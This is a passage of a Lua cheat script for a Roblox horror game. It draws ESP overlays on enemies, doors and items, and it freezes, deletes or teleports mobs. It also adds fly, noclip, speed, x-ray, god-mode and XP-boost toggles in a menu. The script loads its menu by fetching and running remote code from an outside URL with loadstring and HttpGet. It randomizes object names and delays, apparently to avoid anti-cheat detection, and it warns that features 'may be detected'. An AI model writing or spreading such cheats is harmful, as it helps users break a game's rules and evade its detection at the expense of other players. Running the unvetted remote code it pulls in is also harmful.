    local bg = Instance.new("BillboardGui")
    bg.Name = tostring(math.random(100000, 999999))
    bg.AlwaysOnTop = true
    bg.Size = UDim2.new(0, 100, 0, 30)
    bg.StudsOffset = Vector3.new(0, 2, 0)
    bg.Parent = door
    
    local fr = Instance.new("Frame")
    fr.Size = UDim2.new(1, 0, 1, 0)
    fr.BackgroundTransparency = 1
    fr.Parent = bg
    
    local nl = Instance.new("TextLabel")
    nl.Size = UDim2.new(1, 0, 1, 0)
    nl.BackgroundTransparency = 1
    nl.Text = "🚪 " .. door.Name
    nl.TextColor3 = Color3.fromRGB(100, 200, 255)
    nl.TextSize = 11
    nl.Font = Enum.Font.GothamBold
    nl.TextStrokeTransparency = 0.3
    nl.Parent = fr
    
    doorESP[door] = bg
end

-- ESP pour items
local function createItemESP(item)
    if not item.obj or itemESP[item.obj] then return end
    
    local part = item.obj:IsA("Part") and item.obj or item.obj.PrimaryPart
    if not part then return end
    
    local bg = Instance.new("BillboardGui")
    bg.Name = tostring(math.random(100000, 999999))
    bg.AlwaysOnTop = true
    bg.Size = UDim2.new(0, 100, 0, 30)
    bg.StudsOffset = Vector3.new(0, 2, 0)
    bg.Parent = part
    
    local fr = Instance.new("Frame")
    fr.Size = UDim2.new(1, 0, 1, 0)
    fr.BackgroundTransparency = 1
    fr.Parent = bg
    
    local nl = Instance.new("TextLabel")
    nl.Size = UDim2.new(1, 0, 1, 0)
    nl.BackgroundTransparency = 1
    nl.Text = "⭐ " .. item.name
    nl.TextColor3 = Color3.fromRGB(255, 215, 0)
    nl.TextSize = 11
    nl.Font = Enum.Font.GothamBold
    nl.TextStrokeTransparency = 0.3
    nl.Parent = fr
    
    itemESP[item.obj] = bg
end

local function cESP(mb)
    if not mb:FindFirstChild("HumanoidRootPart") then return end
    
    local bg = Instance.new("BillboardGui")
    bg.Name = tostring(math.random(100000, 999999))
    bg.AlwaysOnTop = true
    bg.Size = UDim2.new(0, 100, 0, 50)
    bg.StudsOffset = Vector3.new(0, 3, 0)
    bg.Parent = mb.HumanoidRootPart
    
    local fr = Instance.new("Frame")
    fr.Size = UDim2.new(1, 0, 1, 0)
    fr.BackgroundTransparency = 1
    fr.Parent = bg
    
    -- Nom
    if cfg.e.sn then
        local nl = Instance.new("TextLabel")
        nl.Size = UDim2.new(1, 0, 0, 14)
        nl.BackgroundTransparency = 1
        nl.Text = mb.Name
        nl.TextColor3 = Color3.fromRGB(255, 80, 80)
        nl.TextSize = 12
        nl.Font = Enum.Font.GothamBold
        nl.TextStrokeTransparency = 0.3
        nl.Parent = fr
    end
    
    -- Distance
    if cfg.e.sd then
        local dl = Instance.new("TextLabel")
        dl.Size = UDim2.new(1, 0, 0, 12)
        dl.Position = UDim2.new(0, 0, 0, 14)
        dl.BackgroundTransparency = 1
        dl.Text = "0m"
        dl.TextColor3 = Color3.fromRGB(200, 200, 200)
        dl.TextSize = 10
        dl.Font = Enum.Font.Code
        dl.TextStrokeTransparency = 0.3
        dl.Parent = fr
    end
    
    -- Barre de santé
    if cfg.e.sh then
        local hb = Instance.new("Frame")
        hb.Size = UDim2.new(0.8, 0, 0, 3)
        hb.Position = UDim2.new(0.1, 0, 0, 28)
        hb.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
        hb.BorderSizePixel = 0
        hb.Parent = fr
        
        local hf = Instance.new("Frame")
        hf.Size = UDim2.new(1, 0, 1, 0)
        hf.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
        hf.BorderSizePixel = 0
        hf.Parent = hb
    end
    
    espO[mb] = bg
end

local function uESP()
    if not cfg.e.e then
        for _, e in pairs(espO) do
            if e then e.Enabled = false end
        end
        return
    end
    
    for mb, e in pairs(espO) do
        if mb and mb:FindFirstChild("HumanoidRootPart") and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart") then
            local dst = (mb.HumanoidRootPart.Position - plr.Character.HumanoidRootPart.Position).Magnitude
            
            if dst <= cfg.e.md then
                e.Enabled = true
                
                -- MAJ distance
                if cfg.e.sd then
                    for _, c in pairs(e.Frame:GetChildren()) do
                        if c:IsA("TextLabel") and c.Position.Y.Offset == 14 then
                            c.Text = math.floor(dst) .. "m"
                            
                            -- Couleur selon distance
                            if dst < 50 then
                                c.TextColor3 = Color3.fromRGB(255, 50, 50)
                            elseif dst < 150 then
                                c.TextColor3 = Color3.fromRGB(255, 200, 0)
                            else
                                c.TextColor3 = Color3.fromRGB(200, 200, 200)
                            end
                        end
                    end
                end
                
                -- MAJ santé
                if cfg.e.sh then
                    local h = mb:FindFirstChildOfClass("Humanoid")
                    if h then
                        local hb = e.Frame:FindFirstChild("Frame")
                        if hb then
                            local hf = hb:FindFirstChild("Frame")
                            if hf then
                                local hp = h.Health / h.MaxHealth
                                hf.Size = UDim2.new(hp, 0, 1, 0)
                                
                                -- Couleur santé
                                if hp > 0.6 then
                                    hf.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
                                elseif hp > 0.3 then
                                    hf.BackgroundColor3 = Color3.fromRGB(255, 200, 0)
                                else
                                    hf.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
                                end
                            end
                        end
                    end
                end
            else
                e.Enabled = false
            end
        else
            if e then e:Destroy() end
            espO[mb] = nil
        end
    end
    
    -- MAJ Door ESP
    if cfg.adv.de and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart") then
        for _, door in pairs(doors) do
            if not doorESP[door] then
                createDoorESP(door)
            end
            
            local dst = (door.Position - plr.Character.HumanoidRootPart.Position).Magnitude
            if doorESP[door] then
                doorESP[door].Enabled = dst <= 500
            end
        end
    else
        for _, esp in pairs(doorESP) do
            if esp then esp.Enabled = false end
        end
    end
    
    -- MAJ Item ESP
    if cfg.adv.ie and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart") then
        for _, item in pairs(items) do
            if not itemESP[item.obj] then
                createItemESP(item)
            end
            
            local dst = (item.pos - plr.Character.HumanoidRootPart.Position).Magnitude
            if itemESP[item.obj] then
                itemESP[item.obj].Enabled = dst <= 300
            end
        end
    else
        for _, esp in pairs(itemESP) do
            if esp then esp.Enabled = false end
        end
    end
end

-- Fonctions de contrôle
local function fzMbs()
    spawn(function()
        local cnt = 0
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 15) / 1000)
                mb.HumanoidRootPart.Anchored = true
                cnt = cnt + 1
            end
        end
        ntf("Status", cnt .. " targets locked", 2)
    end)
end

local function ufzMbs()
    spawn(function()
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 15) / 1000)
                mb.HumanoidRootPart.Anchored = false
            end
        end
        ntf("Status", "Targets released", 2)
    end)
end

local function dMbs()
    spawn(function()
        local cnt = 0
        for _, mb in pairs(mbs) do
            if mb then
                wait(math.random(10, 30) / 1000)
                if mb:FindFirstChild("HumanoidRootPart") then
                    mb.HumanoidRootPart.CFrame = CFrame.new(999999, 999999, 999999)
                    wait(0.1)
                end
                mb:Destroy()
                cnt = cnt + 1
                killCount = killCount + 1
            end
        end
        mbs = {}
        ntf("Status", cnt .. " targets removed | Total: " .. killCount, 2)
    end)
end

local function tpMbs()
    spawn(function()
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 20) / 1000)
                local rOff = math.random(10000, 50000)
                mb.HumanoidRootPart.CFrame = CFrame.new(rOff, rOff, rOff)
            end
        end
        ntf("Status", "Targets relocated", 2)
    end)
end

-- NOUVELLES FONCTIONS DE CONTRÔLE

-- Auto-Hide
local function autoHide()
    if not cfg.adv.ah then return end
    
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    
    local plrPos = plr.Character.HumanoidRootPart.Position
    local nearEnemy = false
    
    for _, mb in pairs(mbs) do
        if mb and mb:FindFirstChild("HumanoidRootPart") then
            local dst = (mb.HumanoidRootPart.Position - plrPos).Magnitude
            if dst < 50 then
                nearEnemy = true
                break
            end
        end
    end
    
    if nearEnemy then
        local hideSpot = findNearestHideSpot()
        if hideSpot and hideSpot.dist < 100 then
            plr.Character.HumanoidRootPart.CFrame = CFrame.new(hideSpot.pos)
            ntf("Auto-Hide", "Hidden in " .. hideSpot.obj.Name, 2)
        end
    end
end

-- Teleport to Safe Zone
local function teleportToSafe()
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then
        ntf("Error", "Character not found", 2)
        return
    end
    
    local safe = findNearestSafeZone()
    if safe then
        plr.Character.HumanoidRootPart.CFrame = CFrame.new(safe.p + Vector3.new(0, 5, 0))
        ntf("Teleport", "Moved to " .. safe.n, 2)
    else
        ntf("Error", "No safe zone found", 2)
    end
end

-- Créer un waypoint
local function createWaypoint(name)
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    
    local pos = plr.Character.HumanoidRootPart.Position
    table.insert(waypoints, {name = name or "Waypoint " .. #waypoints + 1, pos = pos})
    ntf("Waypoint", "Created: " .. (name or "Waypoint " .. #waypoints), 2)
end

-- Teleport vers waypoint
local function teleportToWaypoint(index)
    if not waypoints[index] then
        ntf("Error", "Waypoint not found", 2)
        return
    end
    
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    
    plr.Character.HumanoidRootPart.CFrame = CFrame.new(waypoints[index].pos + Vector3.new(0, 5, 0))
    ntf("Teleport", "Moved to " .. waypoints[index].name, 2)
end

-- Fonctions visuelles
local oBr = svc.Lighting.Brightness
local oCt = svc.Lighting.ClockTime
local oFe = svc.Lighting.FogEnd
local oAmb = svc.Lighting.Ambient
local oAtmDensity = 0.3 -- densité atmosphère par défaut
pcall(function()
    for _, ef in pairs(svc.Lighting:GetChildren()) do
        if ef:IsA("Atmosphere") then oAtmDensity = ef.Density end
    end
end)
local xrayParts = {}

local function sFB(en)
    if en then
        spawn(function()
            for i = 0, 1, 0.1 do
                svc.Lighting.Brightness = oBr + i * 2
                svc.Lighting.ClockTime = 12 + (i * 2)
                wait(0.1)
            end
            svc.Lighting.FogEnd = 100000
            svc.Lighting.GlobalShadows = false
        end)
    else
        spawn(function()
            for i = 1, 0, -0.1 do
                svc.Lighting.Brightness = oBr + i * 2
                svc.Lighting.ClockTime = 12 + (i * 2)
                wait(0.1)
            end
            svc.Lighting.GlobalShadows = true
        end)
    end
end

local function sNF(en)
    if en then
        spawn(function()
            for i = 0, 1, 0.1 do
                svc.Lighting.FogEnd = oFe + (100000 - oFe) * i
                wait(0.05)
            end
            for _, ef in pairs(svc.Lighting:GetChildren()) do
                if ef:IsA("Atmosphere") then
                    ef.Density = 0
                end
            end
        end)
    else
        spawn(function()
            for i = 1, 0, -0.1 do
                svc.Lighting.FogEnd = oFe + (100000 - oFe) * i
                wait(0.05)
            end
            svc.Lighting.FogEnd = oFe
            for _, ef in pairs(svc.Lighting:GetChildren()) do
                if ef:IsA("Atmosphere") then
                    ef.Density = oAtmDensity
                end
            end
        end)
    end
end

-- X-Ray Vision
local function toggleXRay(en)
    if en then
        for _, obj in pairs(workspace:GetDescendants()) do
            if obj:IsA("BasePart") then
                -- Sauvegarder l'état original
                if not xrayParts[obj] then
                    xrayParts[obj] = {
                        transparency = obj.Transparency,
                        canCollide = obj.CanCollide
                    }
                end
                
                -- Rendre semi-transparent
                if obj.Name ~= "HumanoidRootPart" then
                    obj.Transparency = 0.7
                end
            end
        end
    else
        -- Restaurer l'état original
        for obj, state in pairs(xrayParts) do
            if obj and obj.Parent then
                obj.Transparency = state.transparency
                obj.CanCollide = state.canCollide
            end
        end
        xrayParts = {}
    end
end

-- Vision Thermique
local thermalColors = {}
local function toggleThermalVision(en)
    if en then
        for _, obj in pairs(workspace:GetDescendants()) do
            if obj:IsA("BasePart") then
                if not thermalColors[obj] then
                    thermalColors[obj] = {color = obj.Color, material = obj.Material}
                end
                
                -- Ennemis = rouge chaud
                local isMob = false
                for _, mb in pairs(mbs) do
                    if obj:IsDescendantOf(mb) then
                        obj.Color = Color3.fromRGB(255, 0, 0)
                        obj.Material = Enum.Material.Neon
                        isMob = true
                        break
                    end
                end
                
                -- Joueur = vert
                if plr.Character and obj:IsDescendantOf(plr.Character) then
                    obj.Color = Color3.fromRGB(0, 255, 0)
                    obj.Material = Enum.Material.Neon
                elseif not isMob then
                    -- Environnement = bleu froid
                    obj.Color = Color3.fromRGB(0, 50, 100)
                    obj.Material = Enum.Material.SmoothPlastic
                end
            end
        end
        
        -- Assombrir l'éclairage
        svc.Lighting.Brightness = 0
        svc.Lighting.Ambient = Color3.fromRGB(0, 20, 50)
    else
        -- Restaurer les couleurs et matériaux d'origine
        for obj, state in pairs(thermalColors) do
            if obj and obj.Parent then
                obj.Color = state.color
                obj.Material = state.material
            end
        end
        thermalColors = {}
        svc.Lighting.Brightness = oBr
        svc.Lighting.Ambient = oAmb
    end
end

-- ========== FLY MODE ==========
local flyData = nil
local function toggleFly(en)
    if en then
        if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
        local hrp = plr.Character.HumanoidRootPart
        local bg = Instance.new("BodyGyro")
        bg.MaxTorque = Vector3.new(9e9, 9e9, 9e9)
        bg.D = 100
        bg.P = 9000
        bg.CFrame = hrp.CFrame
        bg.Parent = hrp
        local bv = Instance.new("BodyVelocity")
        bv.MaxForce = Vector3.new(9e9, 9e9, 9e9)
        bv.Velocity = Vector3.new(0, 0, 0)
        bv.Parent = hrp
        if plr.Character:FindFirstChild("Humanoid") then
            plr.Character.Humanoid.PlatformStand = true
        end
        flyData = {gyro = bg, velocity = bv}
    else
        if flyData then
            pcall(function() flyData.gyro:Destroy() end)
            pcall(function() flyData.velocity:Destroy() end)
            flyData = nil
        end
        if plr.Character and plr.Character:FindFirstChild("Humanoid") then
            plr.Character.Humanoid.PlatformStand = false
        end
    end
end

-- Réinitialiser le fly au respawn
plr.CharacterAdded:Connect(function(char)
    flyData = nil
    if cfg.m.fl then
        wait(1)
        toggleFly(true)
    end
    -- Remettre stats
    char:WaitForChild("Humanoid").WalkSpeed = cfg.m.sp
    char:WaitForChild("Humanoid").JumpPower = cfg.m.jp
end)

-- ========== DASH ==========
local lastDash = 0
local function doDash()
    if tick() - lastDash < 0.5 then return end
    lastDash = tick()
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    local hrp = plr.Character.HumanoidRootPart
    local dashDir = hrp.CFrame.LookVector
    -- Si joueur se déplace, dash dans la direction du mouvement
    local h = plr.Character:FindFirstChild("Humanoid")
    if h and h.MoveDirection.Magnitude > 0.1 then
        dashDir = h.MoveDirection
    end
    local bv = Instance.new("BodyVelocity")
    bv.MaxForce = Vector3.new(9e9, 0, 9e9)
    bv.Velocity = dashDir * 120
    bv.Parent = hrp
    game:GetService("Debris"):AddItem(bv, 0.15)
    ntf("Dash", "→ Dash!", 1)
end

-- ========== AUDIO RADAR ==========
local radarSound = nil
local lastBeepTime = 0
local function setupAudioRadar()
    if radarSound then return end
    radarSound = Instance.new("Sound")
    radarSound.SoundId = "rbxassetid://9125402735" -- beep court
    radarSound.Volume = 0.4
    radarSound.RollOffMaxDistance = 1
    radarSound.Parent = svc.SoundService
end

local function updateAudioRadar()
    if not cfg.adv.ar then return end
    if not radarSound then setupAudioRadar() end
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    local plrPos = plr.Character.HumanoidRootPart.Position
    local closestDist = math.huge
    for _, mb in pairs(mbs) do
        if mb and mb:FindFirstChild("HumanoidRootPart") then
            local d = (mb.HumanoidRootPart.Position - plrPos).Magnitude
            if d < closestDist then closestDist = d end
        end
    end
    if closestDist < cfg.r.rg then
        local interval = math.max(0.1, (closestDist / cfg.r.rg) * 2.5)
        if tick() - lastBeepTime > interval then
            lastBeepTime = tick()
            radarSound.Volume = math.clamp(1 - closestDist / cfg.r.rg, 0.05, 0.8)
            radarSound:Play()
        end
    end
end

-- ========== FLASHLIGHT BOOST ==========
local function applyFlashlightBoost()
    if not plr.Character then return end
    for _, tool in pairs(plr.Character:GetChildren()) do
        if tool:IsA("Tool") then
            for _, obj in pairs(tool:GetDescendants()) do
                if obj:IsA("SpotLight") or obj:IsA("PointLight") or obj:IsA("SurfaceLight") then
                    obj.Brightness = cfg.adv.fb / 5
                    obj.Range = cfg.adv.fb * 0.6
                end
            end
        end
    end
    -- Aussi vérifier dans le backpack
    for _, tool in pairs(plr.Backpack:GetChildren()) do
        if tool:IsA("Tool") then
            for _, obj in pairs(tool:GetDescendants()) do
                if obj:IsA("SpotLight") or obj:IsA("PointLight") or obj:IsA("SurfaceLight") then
                    obj.Brightness = cfg.adv.fb / 5
                    obj.Range = cfg.adv.fb * 0.6
                end
            end
        end
    end
end

-- Input pour le dash (double-tap W ou touche dédiée)
uis.InputBegan:Connect(function(input, gpe)
    if gpe then return end
    if input.KeyCode == Enum.KeyCode.Q and cfg.adv.ds then
        doDash()
    end
end)

-- Chargement de Rayfield
spawn(function()
    wait(math.random(100, 300) / 100)
    
    Rayfield = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()
    
    local Window = Rayfield:CreateWindow({
        Name = "Eternal Fnaf Script",
        LoadingTitle = "Stealth Edition V2 Enhanced",
        LoadingSubtitle = "by Edaward",
        ConfigurationSaving = {
            Enabled = false
        },
        Discord = {
            Enabled = false
        },
        KeySystem = false
    })
    
    -- Créer l'indicateur XP dès le chargement
    createXPIndicator()
    
    -- Radar Tab
    local RadarTab = Window:CreateTab("🗺️ Advanced Radar", 4483362458)
    
    RadarTab:CreateToggle({
        Name = "Enable Radar",
        CurrentValue = false,
        Flag = "RadarEnabled",
        Callback = function(st)
            cfg.r.e = st
            if st then
                cRdr()
                uMbs()
                ntf("Radar", "Activated - " .. #mbs .. " targets detected", 3)
            else
                if rFr then
                    rFr.Parent:Destroy()
                    rFr = nil
                end
            end
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Display Size",
        Range = {150, 400},
        Increment = 10,
        CurrentValue = 200,
        Flag = "RadarSize",
        Callback = function(v)
            cfg.r.s = v
            if rFr then
                rFr.Parent:Destroy()
                rFr = nil
                if cfg.r.e then cRdr() end
            end
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Detection Range",
        Range = {100, 3000},
        Increment = 50,
        CurrentValue = 500,
        Flag = "RadarRange",
        Callback = function(v)
            cfg.r.rg = v
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Scan Speed",
        Range = {1, 10},
        Increment = 1,
        CurrentValue = 3,
        Flag = "ScanSpeed",
        Callback = function(v)
            cfg.r.st = v
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Show Distance",
        CurrentValue = true,
        Flag = "RadarDistance",
        Callback = function(st)
            cfg.r.sd = st
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Range Rings",
        CurrentValue = true,
        Flag = "RangeRings",
        Callback = function(st)
            cfg.r.as = st
            if rFr then
                rFr.Parent:Destroy()
                rFr = nil
                if cfg.r.e then cRdr() end
            end
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Proximity Alert",
        CurrentValue = true,
        Flag = "CloseAlert",
        Callback = function(st)
            cfg.r.ac = st
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Blip Size",
        Range = {4, 20},
        Increment = 1,
        CurrentValue = 8,
        Flag = "BlipSize",
        Callback = function(v)
            cfg.r.bs = v
        end
    })
    
    -- ESP Tab
    local ESPTab = Window:CreateTab("👁️ Enhanced Vision", 4483362458)
    
    ESPTab:CreateToggle({
        Name = "Enable ESP",
        CurrentValue = false,
        Flag = "ESPEnabled",
        Callback = function(st)
            cfg.e.e = st
            if st then ntf("ESP", "Activated", 2) end
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Show Names",
        CurrentValue = true,
        Flag = "ShowName",
        Callback = function(st)
            cfg.e.sn = st
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Show Distance",
        CurrentValue = true,
        Flag = "ShowDistance",
        Callback = function(st)
            cfg.e.sd = st
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Health Bar",
        CurrentValue = true,
        Flag = "ShowHealth",
        Callback = function(st)
            cfg.e.sh = st
        end
    })
    
    ESPTab:CreateSlider({
        Name = "Max Distance",
        Range = {100, 5000},
        Increment = 100,
        CurrentValue = 1000,
        Flag = "MaxDistance",
        Callback = function(v)
            cfg.e.md = v
        end
    })
    
    -- Control Tab
    local CtrlTab = Window:CreateTab("⚙️ Control", 4483362458)
    
    CtrlTab:CreateButton({
        Name = "🔄 Deep Scan",
        Callback = function()
            uMbs()
            dSpZ()
            ntf("Deep Scan", "Found " .. #mbs .. " targets | " .. #spZ .. " spawn zones", 3)
        end
    })
    
    CtrlTab:CreateButton({
        Name = "❄️ Freeze All",
        Callback = function()
            fzMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "🔥 Unfreeze All",
        Callback = function()
            ufzMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "💀 Remove All",
        Callback = function()
            dMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "🚀 Teleport Away",
        Callback = function()
            tpMbs()
        end
    })
    
    CtrlTab:CreateParagraph({Title = "⚠️ Warning", Content = "Advanced functions - use carefully!"})
    
    -- Player Tab
    local PlrTab = Window:CreateTab("🏃 Movement", 4483362458)
    
    PlrTab:CreateSlider({
        Name = "Walk Speed",
        Range = {16, 200},
        Increment = 1,
        CurrentValue = 16,
        Flag = "WalkSpeed",
        Callback = function(v)
            cfg.m.sp = v
            if plr.Character and plr.Character:FindFirstChild("Humanoid") then
                plr.Character.Humanoid.WalkSpeed = v
            end
        end
    })
    
    PlrTab:CreateSlider({
        Name = "Jump Power",
        Range = {50, 200},
        Increment = 5,
        CurrentValue = 50,
        Flag = "JumpPower",
        Callback = function(v)
            cfg.m.jp = v
            if plr.Character and plr.Character:FindFirstChild("Humanoid") then
                plr.Character.Humanoid.JumpPower = v
            end
        end
    })
    
    PlrTab:CreateToggle({
        Name = "NoClip Mode",
        CurrentValue = false,
        Flag = "NoClip",
        Callback = function(st)
            cfg.m.nc = st
        end
    })

    PlrTab:CreateToggle({
        Name = "🛫 Fly Mode",
        CurrentValue = false,
        Flag = "FlyMode",
        Callback = function(st)
            cfg.m.fl = st
            toggleFly(st)
            ntf("Fly", st and "Activé (WASD + Space/Ctrl)" or "Désactivé", 2)
        end
    })

    PlrTab:CreateSlider({
        Name = "Fly Speed",
        Range = {10, 200},
        Increment = 5,
        CurrentValue = 60,
        Flag = "FlySpeed",
        Callback = function(v)
            cfg.m.fsp = v
        end
    })

    PlrTab:CreateToggle({
        Name = "⬆️ Auto-Jump",
        CurrentValue = false,
        Flag = "AutoJump",
        Callback = function(st)
            cfg.m.aj = st
        end
    })

    PlrTab:CreateToggle({
        Name = "⚡ Fast Mode (Speed Max)",
        CurrentValue = false,
        Flag = "FastMode",
        Callback = function(st)
            cfg.m.fa = st
            if plr.Character and plr.Character:FindFirstChild("Humanoid") then
                plr.Character.Humanoid.WalkSpeed = st and 200 or cfg.m.sp
            end
        end
    })

    PlrTab:CreateToggle({
        Name = "💨 Dash (Touche Q)",
        CurrentValue = false,
        Flag = "DashEnable",
        Callback = function(st)
            cfg.adv.ds = st
            ntf("Dash", st and "Activé - appuie sur Q" or "Désactivé", 2)
        end
    })

    -- Visual Tab
    local VisTab = Window:CreateTab("💡 Visual", 4483362458)
    
    VisTab:CreateToggle({
        Name = "FullBright",
        CurrentValue = false,
        Flag = "FullBright",
        Callback = function(st)
            cfg.ms.fb = st
            sFB(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "No Fog",
        CurrentValue = false,
        Flag = "NoFog",
        Callback = function(st)
            cfg.ms.nf = st
            sNF(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "X-Ray Walls",
        CurrentValue = false,
        Flag = "XRay",
        Callback = function(st)
            cfg.adv.xr = st
            toggleXRay(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "Thermal Vision",
        CurrentValue = false,
        Flag = "Thermal",
        Callback = function(st)
            cfg.adv.tv = st
            toggleThermalVision(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "Notifications",
        CurrentValue = true,
        Flag = "Notifications",
        Callback = function(st)
            cfg.ms.n = st
        end
    })
    
    VisTab:CreateSlider({
        Name = "🔦 Flashlight Boost",
        Range = {10, 500},
        Increment = 10,
        CurrentValue = 100,
        Flag = "FlashlightBoost",
        Callback = function(v)
            cfg.adv.fb = v
            applyFlashlightBoost()
        end
    })

    VisTab:CreateButton({
        Name = "🔦 Apply Flashlight Boost",
        Callback = function()
            applyFlashlightBoost()
            ntf("Flashlight", "Boost x" .. cfg.adv.fb .. " appliqué", 2)
        end
    })

    VisTab:CreateButton({
        Name = "🔄 Rejoin Server",
        Callback = function()
            svc.TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId)
        end
    })
    
    -- NOUVEL ONGLET: Détection Avancée
    local AdvTab = Window:CreateTab("🔍 Advanced Detection", 4483362458)
    
    AdvTab:CreateToggle({
        Name = "Predictive Trajectory",
        CurrentValue = false,
        Flag = "PredTraject",
        Callback = function(st)
            cfg.adv.pt = st
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Movement History (Trails)",
        CurrentValue = false,
        Flag = "MobTrails",
        Callback = function(st)
            cfg.adv.th = st
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Gaze Detection",
        CurrentValue = false,
        Flag = "GazeDetect",
        Callback = function(st)
            cfg.adv.gd = st
            if st then
                ntf("Gaze Detection", "Mobs looking at you = Purple on radar", 3)
            end
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Door ESP",
        CurrentValue = false,
        Flag = "DoorESP",
        Callback = function(st)
            cfg.adv.de = st
            if st then
                detectDoors()
                ntf("Door ESP", "Found " .. #doors .. " doors", 2)
            end
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Item ESP",
        CurrentValue = false,
        Flag = "ItemESP",
        Callback = function(st)
            cfg.adv.ie = st
            if st then
                detectItems()
                ntf("Item ESP", "Found " .. #items .. " items", 2)
            end
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Safe Zones Display",
        CurrentValue = true,
        Flag = "SafeZones",
        Callback = function(st)
            cfg.adv.sz = st
        end
    })
    
    AdvTab:CreateToggle({
        Name = "Radar Vibration",
        CurrentValue = false,
        Flag = "RadarVibrate",
        Callback = function(st)
            cfg.adv.rv = st
        end
    })

    AdvTab:CreateToggle({
        Name = "🔊 Audio Radar (Beep selon distance)",
        CurrentValue = false,
        Flag = "AudioRadar",
        Callback = function(st)
            cfg.adv.ar = st
            if st then
                setupAudioRadar()
                ntf("Audio Radar", "Activé - bip plus rapide = plus proche", 3)
            end
        end
    })

    AdvTab:CreateToggle({
        Name = "🎵 Son Directionnel",
        CurrentValue = false,
        Flag = "DirSound",
        Callback = function(st)
            cfg.adv.sd = st
            if st then
                ntf("Son Directionnel", "Son 3D activé pour les entités", 3)
            end
        end
    })

    AdvTab:CreateParagraph({Title = "ℹ️ Info", Content = "Advanced detection features for better awareness."})
    
    -- NOUVEL ONGLET: Survival Tools
    local SurvTab = Window:CreateTab("🛡️ Survival Tools", 4483362458)
    
    SurvTab:CreateToggle({
        Name = "Auto-Hide (Danger < 50m)",
        CurrentValue = false,
        Flag = "AutoHide",
        Callback = function(st)
            cfg.adv.ah = st
            if st then
                ntf("Auto-Hide", "Will auto-hide when enemy < 50m", 3)
            end
        end
    })
    
    SurvTab:CreateButton({
        Name = "🏃 Teleport to Safe Zone",
        Callback = function()
            teleportToSafe()
        end
    })
    
    SurvTab:CreateButton({
        Name = "📍 Create Waypoint Here",
        Callback = function()
            createWaypoint()
        end
    })
    
    SurvTab:CreateButton({
        Name = "↩️ Teleport to Last Waypoint",
        Callback = function()
            if #waypoints > 0 then
                teleportToWaypoint(#waypoints)
            else
                ntf("Error", "No waypoints created", 2)
            end
        end
    })
    
    SurvTab:CreateToggle({
        Name = "God Mode (Experimental)",
        CurrentValue = false,
        Flag = "GodMode",
        Callback = function(st)
            cfg.adv.gm = st
            if st then
                ntf("God Mode", "Activated (may not work in all games)", 3)
            end
        end
    })
    
    SurvTab:CreateToggle({
        Name = "Infinite Sprint",
        CurrentValue = false,
        Flag = "InfSprint",
        Callback = function(st)
            cfg.adv.ds = st
        end
    })
    
    SurvTab:CreateParagraph({Title = "⚠️ Warning", Content = "Survival tools - some features may be detected!"})
    
    -- NOUVEL ONGLET: Statistics
    local StatsTab = Window:CreateTab("📊 Statistics", 4483362458)
    
    StatsTab:CreateParagraph({Title = "Session Stats", Content = "Track your survival progress"})
    
    StatsTab:CreateButton({
        Name = "📈 Show Stats",
        Callback = function()
            local sessionTime = math.floor(tick() - sessionStartTime)
            local minutes = math.floor(sessionTime / 60)
            local seconds = sessionTime % 60
            
            ntf("Statistics", string.format(
                "Session Time: %dm %ds\nKills: %d\nMobs Active: %d\nDanger Score: %d\nBonus XP: %d",
                minutes, seconds, killCount, #mbs, cfg.adv.dg, math.floor(cfg.xp.totalXPGained)
            ), 5)
        end
    })
    
    StatsTab:CreateButton({
        Name = "🔄 Reset Kill Counter",
        Callback = function()
            killCount = 0
            ntf("Reset", "Kill counter reset", 2)
        end
    })
    
    StatsTab:CreateButton({
        Name = "🔄 Reset Session Timer",
        Callback = function()
            sessionStartTime = tick()
            ntf("Reset", "Session timer reset", 2)
        end
    })
    
    StatsTab:CreateLabel("Real-time monitoring active")
    
    -- ========== NOUVEL ONGLET: DOUBLE XP ==========
    local XPTab = Window:CreateTab("⭐ XP Boost", 4483362458)
    
    XPTab:CreateParagraph({Title = "💎 XP Multiplier System", Content = "Automatically multiply all XP gains from dungeons and kills!"})
    
    XPTab:CreateToggle({
        Name = "🚀 Enable XP Boost",
        CurrentValue = false,
        Flag = "DoubleXP",
